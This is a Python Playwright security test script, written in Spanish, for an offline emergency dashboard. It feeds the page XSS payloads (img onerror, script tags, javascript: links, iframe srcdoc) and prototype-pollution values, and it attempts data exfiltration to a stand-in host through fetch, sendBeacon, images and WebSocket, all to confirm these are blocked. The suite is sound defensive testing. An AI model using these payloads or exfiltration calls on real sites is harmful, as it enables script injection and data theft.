# ¿Se puede dañar el tablero con datos torcidos, copias ajenas o programas metidos? ¿Que sale del equipo? No usa internet
# Uso: python seguridad.py guardado | copia | programa | sinred | version | viejo
import sys,json,re,os,shutil,tempfile,threading,http.server,functools,pathlib,urllib.request
from playwright.sync_api import sync_playwright
from falso import Falso
from comun import pagina
U=pagina(); que=sys.argv[1] if len(sys.argv)>1 else 'guardado'; mal=[]; H='2027-01-12T16:05:00'; CL='antes_de_oscurecer_v1'
F=pathlib.Path(urllib.request.url2pathname(U[8:])); LISTO="()=>typeof RES!=='undefined'&&RES&&!cargando&&DAT&&DAT.c===E.canton"
def ve(que,bien,x=''):
    print('  bien ' if bien else '  FALLA',que,'' if bien and not isinstance(x,str) else str(x)[:400]); bien or mal.append(que)
with sync_playwright() as p:
    b=p.chromium.launch(channel='msedge')
    def abre(url=U,ini='',espera=True,**k):
        c=b.new_context(viewport={'width':1360,'height':900},locale='es-EC',timezone_id='America/Guayaquil',accept_downloads=True); g=c.new_page(); g.er=[]; g.con=[]; g.on('pageerror',lambda e:g.er.append(str(e)[:200])); g.on('console',lambda m:g.con.append(m.text) if m.type=='error' else None); g.f=Falso(H,mm=.3,ec=.5,**k); g.f.instala(g); g.clock.install(time=g.f.n)
        if ini: g.add_init_script(ini)
        g.goto(url); espera and g.wait_for_function(LISTO,timeout=40000); return g
    def fin(g): ve('el programa no se detuvo',not g.er,g.er[:2] or ''); g.context.close()
    XS='<img src=x onerror=window.mal=1><script>window.mal=1</script>'
    if que=='guardado':
        for n,j in {'texto roto':'{"sect":','tipos cambiados':'{"sect":5,"alb":"x","marc":null,"man":[1],"bot":7,"reg":"a","dec":3}','lista en vez de objeto':'[1,2,3]','canton con programa':json.dumps(dict(canton=XS,prov=XS)),
            'sectores raros':json.dumps(dict(sect={'0801':[None,5,{'n':None},{'n':XS,'t':XS,'q':XS,'s':'javascript:window.mal=1','ids':'x'},{'n':'Bueno','ids':['1',2,None,'080150001001001']}]},alb={'0801':[{'n':XS,'q':XS,'l':'mil'}]})),
            'lecturas raras':json.dumps(dict(bot={'0801':{'__proto__':[{'t':1,'n':2}],XS:[{'t':1798000000000,'n':1e99},{'t':1798000000000,'n':12}],'toString':[{'t':1798000000000,'n':3}]}},man={'0801':{'d':'2027-01-12','p72':'<b>','noche':-4}}))}.items():
            g=abre(ini=f"if(!sessionStorage.z){{sessionStorage.z=1;localStorage.setItem('{CL}',{json.dumps(j)});localStorage.setItem('ado_sat',{json.dumps(j)});localStorage.setItem('ado_pro',{json.dumps(j)})}}")
            for t in('gente','noche','maquinas','papeles','prueba','decidir'): g.click(f'.tabs [data-t={t}]'); g.wait_for_timeout(60)
            ve(f'{n}: abre y no ejecuta nada',not g.evaluate('()=>window.mal') and not g.evaluate("()=>document.querySelectorAll('main img[src=x],main script,a[href^=\"javascript\"]').length")); fin(g)
        g=abre(ini=f"if(!sessionStorage.z){{sessionStorage.z=1;localStorage.setItem('{CL}','{{roto')}}"); ve('lo que no se pudo leer se guarda aparte, no se pierde',g.evaluate(f"()=>localStorage.getItem('{CL}_danado')")=='{roto'); fin(g)
    if que=='copia':
        T=pathlib.Path(tempfile.mkdtemp()); g=abre(); g.click('.tabs [data-t=gente]'); D=[]; g.on('dialog',lambda d:(D.append(d.message),d.accept())); est="()=>JSON.stringify([sectores().length,sectores()[0].n,albergues().length])"; antes=g.evaluate(est)
        def mete(n,t): (T/n).write_text(t,encoding='utf8'); D.clear(); g.evaluate("()=>{document.querySelector('#copia-n').textContent=''}"); g.set_input_files('#f-abre',str(T/n)); g.wait_for_function("()=>document.querySelector('#copia-n').textContent",timeout=15000); return g.inner_text('#copia-n')
        for n,t in {'otra cosa':'{"hola":1}','no es json':'<html>','lista':'[]','sin sectores':'{"app":"antes de oscurecer","sect":{}}','sect es lista':'{"app":"antes de oscurecer","sect":[1]}','canton que no existe':'{"app":"antes de oscurecer","sect":{"9999":[{"n":"A"}]}}'}.items():
            r=mete(n+'.json',t); ve(f'copia mala, {n}: la rechaza y no cambia nada',g.evaluate(est)==antes and not D and r,r)
        r=mete('enorme.json','{"app":"antes de oscurecer","x":"'+'a'*5_100_000+'"}'); ve('copia enorme: la rechaza','demasiado grande' in r,r)
        j=json.dumps(dict(app='antes de oscurecer',fecha='2026-12-30T12:00:00Z',canton=XS,sect={'0801':[{'n':XS,'t':XS,'q':XS,'s':'javascript:window.mal=1','of':1,'fo':XS,'ids':['1']}]*400,'__proto__':{'x':1}},alb={'0801':[{'n':XS,'q':XS,'l':-5}]},marc={'0801':{'d':'2027-01-12','orden':True}},bot={'0801':{}}))
        r=mete('danina.json',j); ve('copia dañina: pregunta y dice que reemplaza',len(D)==1 and 'Reemplaza' in D[0] and 'Esmeraldas: 300 sectores' in D[0],D)
        for t in('noche','papeles','decidir','gente'): g.click(f'.tabs [data-t={t}]'); g.wait_for_timeout(80)
        ve('no ejecuta nada ni deja enlaces con programa',not g.evaluate('()=>window.mal') and not g.evaluate("()=>document.querySelectorAll('main img[src=x],main script,a[href^=\"javascript\"]').length")); ve('no toca marcas ni lecturas',not g.evaluate("()=>document.querySelector('#f-orden').checked"))
        g.click('#b-deshace'); ve('deshacer deja todo como antes',g.evaluate(est)==antes,g.evaluate(est))
        with g.expect_download() as d: g.click('#b-guarda')
        d.value.save_as(T/'buena.json'); r=mete('buena2.json',(T/'buena.json').read_text(encoding='utf8')); ve('una copia propia abre igual','Copia abierta' in r and g.evaluate(est)==antes,r)
        g.evaluate("()=>{botella()['Prueba']=[{t:Date.now(),n:4,v:0}];sectores().push({n:'Mio',t:'',mv:0,of:0,q:'',s:'',ap:0,ids:[]});guarda()}"); D.clear()
        with g.expect_navigation(): g.evaluate("()=>{setTimeout(()=>document.querySelector('#b-borra').click(),50)}")
        g.wait_for_function(LISTO,timeout=40000); ve('borrar todo: pregunta y no queda nada escrito por la persona',len(D)==1 and g.evaluate("()=>!sectores().some(s=>s.n==='Mio')&&!Object.keys(botella()).length&&!/Mio|Prueba/.test(JSON.stringify(localStorage))"),D); fin(g); shutil.rmtree(T)
    if que=='programa':
        g=abre(); g.evaluate("""()=>{const s=document.createElement('script');s.textContent='window.mal=1';document.body.append(s);const d=document.createElement('div');d.innerHTML='<img src=x onerror="window.mal=2"><a id=tr href="javascript:window.mal=3">x</a><iframe srcdoc="<script>parent.mal=4<\\/script>"></iframe>';document.body.append(d);document.querySelector('#tr').click();const q=document.createElement('script');q.src='https://ejemplo.org/x.js';document.body.append(q);const b=document.createElement('base');b.href='https://ejemplo.org/';document.head.append(b)}"""); g.wait_for_timeout(700); ve('un programa metido en la pagina no corre',not g.evaluate('()=>window.mal'),g.evaluate('()=>window.mal'))
        ve('no se puede mandar nada a otro sitio',g.evaluate("async()=>{const r=[];for(const f of[()=>fetch('https://ejemplo.org/?d=1'),()=>fetch('https://ejemplo.org/',{method:'POST',mode:'no-cors',body:'x'}),async()=>{if(!navigator.sendBeacon('https://ejemplo.org/','x'))throw 1},()=>new Promise((a,b)=>{const i=new Image();i.onload=a;i.onerror=b;i.src='https://ejemplo.org/i.png'}),()=>new Promise((a,b)=>{const w=new WebSocket('wss://ejemplo.org/');w.onopen=a;w.onerror=b})])try{await f();r.push('paso')}catch(e){r.push('no')}return r.join()}").count('no')>=4 and not [u for u in g.f.fuera if 'ejemplo' in u],g.f.fuera)
        ve('no se ejecuta texto como programa',g.evaluate("()=>{const s=document.createElement('button');s.setAttribute('onclick','window.mal=5');document.body.append(s);s.click();return new Promise(o=>setTimeout(()=>{try{new Function('window.mal=6')()}catch(e){}try{(0,eval)('window.mal=7')}catch(e){}o(!window.mal)},30))}"),g.evaluate('()=>window.mal'))
        S=sorted({re.match(r'https://[^/]+',u)[0] for u in g.f.pedidos}); ve('solo se conecta con',set(S)<={'https://gibs.earthdata.nasa.gov','https://api.open-meteo.com','https://pedrolozano120.github.io'} and not g.f.fuera,', '.join(S)); ve('no manda cookies ni de que pagina viene',not any('cookie' in h or 'referer' in h for h in g.f.cab)); ve('no deja cookies',g.evaluate('()=>document.cookie')=='' and not g.context.cookies())
        g.click('.tabs [data-t=gente]'); g.fill('#nuevo-n','SECRETO-77'); g.evaluate("()=>{botella()['SECRETO-77']=[{t:Date.now(),n:4,v:0}];guarda();calcula()}"); g.wait_for_function(LISTO); ve('lo que se escribe no sale en ningun pedido',not any('SECRETO' in u for u in g.f.pedidos)); g.context.close()
        s=F.read_text(encoding='utf8'); T=pathlib.Path(tempfile.mkdtemp()); i=s.index("'use strict';"); (T/'cambiada.html').write_text(s[:i]+"window.mal=1;"+s[i:],encoding='utf8',newline='\n'); g=abre((T/'cambiada.html').as_uri(),espera=False); g.wait_for_timeout(600); ve('si alguien cambia el programa sin volver a sellarlo, no corre y lo dice',not g.evaluate('()=>window.mal') and g.is_visible('#viejo'),g.inner_text('#viejo')); g.context.close(); shutil.rmtree(T)
    if que=='sinred':
        T=pathlib.Path(tempfile.mkdtemp()); shutil.copy(F,T/'index.html'); E=next((d for d in(pathlib.Path(os.environ.get('EXTRA','.')),F.parent,F.parent/'codigo'/'publicacion') if (d/'sw.js').exists()),None); assert E,'no encuentro sw.js'
        for n in('sw.js','manifest.webmanifest','icono-192.png','icono-512.png'): shutil.copy(E/n,T/n)
        class M(http.server.SimpleHTTPRequestHandler):
            def log_message(s,*a): pass
        M.extensions_map={**M.extensions_map,'.webmanifest':'application/manifest+json','.js':'text/javascript'}; sv=http.server.ThreadingHTTPServer(('127.0.0.1',0),functools.partial(M,directory=str(T))); threading.Thread(target=sv.serve_forever,daemon=True).start(); W=f'http://127.0.0.1:{sv.server_port}/'
        g=abre(W); g.wait_for_function("()=>navigator.serviceWorker.ready.then(r=>!!r.active)",timeout=20000); ve('queda guardada al abrirla una vez',g.evaluate("async()=>{const k=await caches.keys(),c=await caches.open(k[0]);return k.join()+' '+(await c.keys()).map(r=>new URL(r.url).pathname).join()}")=='ado-1 /',g.evaluate("async()=>(await caches.keys()).join()")); ve('icono y manifiesto llegan',g.evaluate("async()=>(await Promise.all([...document.querySelectorAll('link[rel=manifest],link[rel=apple-touch-icon]')].map(l=>new Promise(o=>{const i=new Image();if(l.rel==='manifest')return o('m');i.onload=()=>o('i');i.onerror=()=>o('mal');i.src=l.href})))).join()")=='m,i')
        sv.shutdown(); sv.server_close(); g.reload(); g.wait_for_function(LISTO,timeout=40000); ve('sin servidor vuelve a abrir, completa',g.evaluate("()=>window.ADO===1&&DAT.id.length>1000"))
        g.goto(W+'index.html'); g.wait_for_function(LISTO,timeout=40000); ve('tambien con index.html',g.evaluate("()=>window.ADO")==1); fin(g); shutil.rmtree(T)
    if que=='version':
        for v,sale in(('{"v":"1.3","fecha":"2026-12-29"}',0),('{"v":"1.10","fecha":"2027-02-03","nota":"Corrige la lista de advertencias."}',1),('{"v":"0.9"}',0),('{"v":"<img src=x onerror=window.mal=1>"}',0),('{"v":"9.9","fecha":"<b>","nota":"<img src=x onerror=window.mal=1>"}',1),('[1]',0),('nada',0),(None,0)):
            g=abre(ver=v); g.wait_for_timeout(300); ve(f'version {v}: {"avisa" if sale else "no avisa"}',g.is_visible('#nueva')==bool(sale) and not g.evaluate('()=>window.mal') and not g.locator('#nueva img').count(),g.inner_text('#nueva') if sale else ''); fin(g)
    if que=='viejo':
        g=abre(ini='delete window.DecompressionStream;delete Array.prototype.at'); ve('sin DecompressionStream ni Array.at (iPhone con iOS 15) abre igual',g.evaluate("()=>typeof DecompressionStream==='undefined'&&DAT.id.length>1000")); a=g.evaluate("async()=>{const o={};for(const c in PAQ){const u=new Uint8Array(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(JSON.stringify(await infla(PAQ[c])))));o[c]=[...u].slice(0,8).join()}return o}") if g.evaluate('()=>!!(window.crypto&&crypto.subtle)') else g.evaluate("async()=>{const o={};for(const c in PAQ)o[c]=JSON.stringify(await infla(PAQ[c])).length;return o}"); fin(g)
        g=abre(); c=g.evaluate("async()=>{const o={};for(const c in PAQ){const u=new Uint8Array(await crypto.subtle.digest('SHA-256',new TextEncoder().encode(JSON.stringify(await infla(PAQ[c])))));o[c]=[...u].slice(0,8).join()}return o}") if g.evaluate('()=>!!(window.crypto&&crypto.subtle)') else g.evaluate("async()=>{const o={};for(const c in PAQ)o[c]=JSON.stringify(await infla(PAQ[c])).length;return o}"); ve(f'los {len(c)} paquetes salen identicos',a==c and len(c)==29); fin(g)
        # equipo lento: los datos del canton tardan, y mientras tanto se toca todo en todas las pestañas
        TOCA=r"""()=>{let n=0;for(const e of document.querySelectorAll('button,select,input,canvas')){if(!e.getBoundingClientRect().width||e.id==='canton')continue;const da=t=>e.dispatchEvent(new Event(t,{bubbles:true}));if(e.tagName==='SELECT'){const o=[...e.options].filter(o=>!o.disabled);if(o.length)e.value=o[n%o.length].value;da('input');da('change')}else if(e.tagName==='INPUT'&&/range|text|search|number/.test(e.type)){e.value=e.type==='range'?e.max:e.type==='number'?'5':'San';da('input');da('change')}else if(e.tagName==='CANVAS'){const r=e.getBoundingClientRect();for(const t of['pointerdown','pointermove','pointerup'])e.dispatchEvent(new PointerEvent(t,{bubbles:true,pointerId:1,clientX:r.x+r.width/2,clientY:r.y+r.height/2}));e.dispatchEvent(new KeyboardEvent('keydown',{key:'+',bubbles:true}))}else if(e.type!=='file')e.click();n++}return n}"""
        g=abre(ini="for(const k of['text','arrayBuffer']){const f=Response.prototype[k];Response.prototype[k]=async function(){await new Promise(r=>setTimeout(r,this.url?0:2500));return f.call(this)}}",espera=False); n=0; V=set()
        for v in range(60):
            if g.evaluate("()=>typeof DAT!=='undefined'&&!!DAT"): break
            if g.evaluate("()=>!!window.ADO"): V.add(g.evaluate("t=>{const b=document.querySelectorAll('.tabs button')[t];b.click();return b.dataset.t}",v%6)); n+=g.evaluate(TOCA)
        g.wait_for_function("()=>DAT&&!cargando",timeout=60000); g.wait_for_timeout(300); ve(f'tocar todo antes de tiempo no daña nada ({n} toques en {len(V)} pestañas)',len(V)==6 and not g.is_visible('#fallo'),str(V)+' '+g.inner_text('#fallo')); fin(g)
        g=abre(ini="localStorage.setItem=()=>{throw Error('lleno')};Storage.prototype.setItem=()=>{throw Error('lleno')}"); g.click('.tabs [data-t=noche]'); g.evaluate("()=>guarda()"); ve('sin sitio para guardar: avisa',g.is_visible('#nosave')); fin(g)
        c=b.new_context(java_script_enabled=False); g=c.new_page(); g.goto(U); ve('sin JavaScript: dice la regla','72 horas cayeron 30 mm' in g.inner_text('body'),g.inner_text('body')[:300]); c.close()
        g=b.new_page(); Falso(H).instala(g); g.goto('about:blank'); T=pathlib.Path(tempfile.mkdtemp()); (T/'marco.html').write_text(f'<iframe src="{U}" width=1200 height=800></iframe>',encoding='utf8'); g.goto((T/'marco.html').as_uri()); f=g.frame_locator('iframe'); f.locator('#marco').wait_for(state='visible',timeout=15000); ve('dentro de otra pagina: lo dice',True,f.locator('#marco').inner_text()); shutil.rmtree(T)
    b.close()
print('errores:',mal or 'ninguno')
